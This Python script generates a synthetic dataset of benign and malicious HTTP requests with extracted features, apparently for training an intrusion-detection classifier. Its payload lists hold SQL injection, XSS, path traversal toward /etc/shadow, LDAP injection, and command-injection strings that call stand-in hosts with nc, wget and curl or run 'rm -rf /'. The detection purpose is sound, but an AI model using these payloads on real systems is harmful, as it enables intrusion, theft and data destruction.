

import pandas as pd
import numpy as np
import random
from urllib.parse import quote

# Attack patterns
SQL_PATTERNS = [
    "admin' OR '1'='1", "admin' OR 1=1--", "' UNION SELECT * FROM users--",
    "1' AND '1'='1", "admin'--", "' OR 'x'='x", "1; DROP TABLE users--",
    "admin') OR ('1'='1", "' OR 1=1#", "admin' /*", "' UNION ALL SELECT NULL--"
]

XSS_PATTERNS = [
    "<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>",
    "javascript:alert(document.cookie)", "<iframe src='evil.com'>",
    "<svg onload=alert(1)>", "<body onload=alert('XSS')>",
    "<script>document.location='http://evil.com'</script>",
    "<img src='x' onerror='alert(1)'>", "';alert(1);//"
]

TRAVERSAL_PATTERNS = [
    "../../etc/passwd", "../../../windows/system32",
    "....//....//etc/passwd", "..%2F..%2Fetc%2Fpasswd",
    "../../../boot.ini", "../../../../../../etc/shadow"
]

CMD_INJECTION = [
    "; ls -la", "| cat /etc/passwd", "&& whoami", "; cat /etc/shadow",
    "| nc evil.com 1234", "; wget http://evil.com/shell.sh",
    "&& curl http://attacker.com", "; rm -rf /", "$(whoami)"
]

LDAP_INJECTION = [
    "*)(uid=*", "*)(objectClass=*", "admin*", "*)(|(uid=*))",
    "*(|(uid=admin))", "*)(cn=*"
]

def generate_normal_requests(n=1000):
    """Generate normal HTTP requests"""
    paths = ['/home', '/about', '/contact', '/login', '/search', 
             '/profile', '/dashboard', '/settings', '/help']
    
    normal_queries = [
        'user=john', 'page=1', 'id=123', 'search=python',
        'category=books', 'sort=asc', 'limit=10', 'name=test',
        'email=user@example.com', 'phone=1234567890'
    ]
    
    data = []
    for _ in range(n):
        path = random.choice(paths)
        query = random.choice(normal_queries) if random.random() > 0.3 else ''
        
        # Extract features
        features = extract_http_features(path, query, label=0)
        data.append(features)
    
    return data

def generate_attack_requests(n_per_type=200):
    """Generate attack requests"""
    data = []
    
    # SQL Injection attacks
    for _ in range(n_per_type):
        path = random.choice(['/login', '/search', '/admin'])
        attack = random.choice(SQL_PATTERNS)
        query = f"username={attack}&password=test"
        features = extract_http_features(path, query, label=1, attack_type='SQL')
        data.append(features)
    
    # XSS attacks
    for _ in range(n_per_type):
        path = random.choice(['/search', '/comment', '/post'])
        attack = random.choice(XSS_PATTERNS)
        query = f"q={quote(attack)}"
        features = extract_http_features(path, query, label=1, attack_type='XSS')
        data.append(features)
    
    # Directory Traversal
    for _ in range(n_per_type):
        path = '/files'
        attack = random.choice(TRAVERSAL_PATTERNS)
        query = f"file={attack}"
        features = extract_http_features(path, query, label=1, attack_type='Traversal')
        data.append(features)
    
    # Command Injection
    for _ in range(n_per_type):
        path = random.choice(['/exec', '/run', '/cmd'])
        attack = random.choice(CMD_INJECTION)
        query = f"cmd={quote(attack)}"
        features = extract_http_features(path, query, label=1, attack_type='CMD')
        data.append(features)
    
    # LDAP Injection
    for _ in range(n_per_type):
        path = '/search'
        attack = random.choice(LDAP_INJECTION)
        query = f"user={attack}"
        features = extract_http_features(path, query, label=1, attack_type='LDAP')
        data.append(features)
    
    return data

def extract_http_features(path, query, label, attack_type=None):
    """Extract features from HTTP request"""
    
    # Convert to lowercase for pattern matching
    query_lower = query.lower()
    path_lower = path.lower()
    
    features = {
        # Basic features
        'path_length': len(path),
        'query_length': len(query),
        'num_params': query.count('&') + 1 if query else 0,
        'num_special_chars': sum(query.count(c) for c in "';\"<>{}[]()"),
        
        # SQL Injection indicators
        'has_quote': 1 if "'" in query or '"' in query else 0,
        'has_or': 1 if ' or ' in query_lower or 'or 1=1' in query_lower else 0,
        'has_union': 1 if 'union' in query_lower else 0,
        'has_select': 1 if 'select' in query_lower else 0,
        'has_comment': 1 if '--' in query or '/*' in query or '#' in query else 0,
        'has_equals': query.count('='),
        
        # XSS indicators
        'has_script': 1 if '<script>' in query_lower else 0,
        'has_javascript': 1 if 'javascript:' in query_lower else 0,
        'has_onerror': 1 if 'onerror' in query_lower else 0,
        'has_alert': 1 if 'alert(' in query_lower else 0,
        'has_html_tags': 1 if '<' in query and '>' in query else 0,
        
        # Directory Traversal indicators
        'has_dotdot': query.count('..'),
        'has_slash': query.count('/') + query.count('\\'),
        'has_etc': 1 if '/etc/' in query_lower or 'etc/' in query_lower else 0,
        'has_system': 1 if 'system32' in query_lower or 'windows' in query_lower else 0,
        
        # Command Injection indicators
        'has_semicolon': query.count(';'),
        'has_pipe': query.count('|'),
        'has_ampersand': query.count('&&'),
        'has_cat': 1 if 'cat ' in query_lower or '| cat' in query_lower else 0,
        'has_ls': 1 if ' ls' in query_lower else 0,
        'has_cmd': 1 if 'cmd=' in query_lower or 'exec' in query_lower else 0,
        
        # LDAP Injection indicators
        'has_asterisk': query.count('*'),
        'has_uid': 1 if 'uid=' in query_lower else 0,
        'has_ldap_pattern': 1 if '*)(' in query else 0,
        
        # Admin/sensitive indicators
        'has_admin': 1 if 'admin' in query_lower or 'admin' in path_lower else 0,
        'has_root': 1 if 'root' in query_lower else 0,
        'has_password': 1 if 'password' in query_lower or 'passwd' in query_lower else 0,
        
        # Statistical features
        'avg_word_length': np.mean([len(w) for w in query.split('&')]) if query else 0,
        'entropy': calculate_entropy(query) if query else 0,
        
        # Label
        'label': label
    }
    
    return features

def calculate_entropy(text):
    """Calculate Shannon entropy of text"""
    if not text:
        return 0
    
    entropy = 0
    for x in range(256):
        p_x = text.count(chr(x)) / len(text)
        if p_x > 0:
            entropy += - p_x * np.log2(p_x)
    return entropy

def main():
    print("🔨 Generating HTTP Attack Dataset...")
    print("="*60)
    
    # Generate datasets
    print("Generating normal requests...")
    normal_data = generate_normal_requests(n=2000)
    
    print("Generating attack requests...")
    attack_data = generate_attack_requests(n_per_type=400)
    
    # Combine and create DataFrame
    all_data = normal_data + attack_data
    df = pd.DataFrame(all_data)
    
    # Shuffle
    df = df.sample(frac=1, random_state=42).reset_index(drop=True)
    
    # Save
    df.to_csv('http_attack_dataset.csv', index=False)
    
    print("\n Dataset created successfully!")
    print(f" Total samples: {len(df)}")
    print(f"   Normal: {(df['label']==0).sum()}")
    print(f"   Attacks: {(df['label']==1).sum()}")
    print(f" Saved as: http_attack_dataset.csv")
    print("\nFeatures extracted: 33")
    print(f"Feature names: {list(df.columns)}")

if __name__ == "__main__":
    main()
